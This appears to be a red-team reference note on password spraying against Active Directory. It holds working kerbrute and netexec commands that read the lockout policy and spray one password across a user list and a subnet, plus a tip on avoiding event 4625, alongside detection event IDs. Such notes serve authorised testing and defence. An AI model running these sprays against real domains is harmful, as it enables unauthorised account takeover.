---
note_id: AD-2-04
title: "Password spraying"
type: technique
phase: initial
mitre: [T1110.003]
impact_tier: standard
state_modifying: false
tools: [kerbrute, netexec]
canvas_node_id: 4d9b842ef642
tags: [active-directory, technique, phase/initial, mitre/T1110.003]
---

# Password spraying

**MITRE:** `T1110.003`  |  **Phase:** `initial`  |  **Tools:** `kerbrute`, `netexec`
> **Detection:** 4625 bursts across many accounts from one source.

---

### Affected object / attribute
**User credentials** — one password across many users.

### Concept (deep)
Try **one password across many users** (avoids lockout per user, but watch the domain lockout policy). Prefer `kerbrute` (no 4625) or modules that respect lockout thresholds.

### Commands
```bash
# ── Read lockout policy ─────────────────────────────────────────────
nxc smb 10.10.10.5 -u lowpriv -p '' --pass-pol

# ── Kerbrute password spray ─────────────────────────────────────────
kerbrute passwordspray -d corp.local users.txt 'Spring2026!' --dc 10.10.10.5

# ── NetExec spray ────────────────────────────────────────────────────
nxc smb 10.10.10.0/24 -u users.txt -p 'Spring2026!' --continue-on-success
```

### Detection
**4625/4771 bursts** per account; **4768 pre-auth failures**; smart lockout + conditional access.

---

## Connections
- **Parent MOC:** [[02 - Initial Access & Foothold]]
- **Upstream / Prerequisites:** [[M1 - Target Attack Map]] *(user list)*
- **Downstream / Next Steps:** [[M2 - Domain Foothold]] *(valid creds)*
- **Tools Used:** [[kerbrute]], [[NetExec]]
- **Visual Map:** [[AD.canvas]]
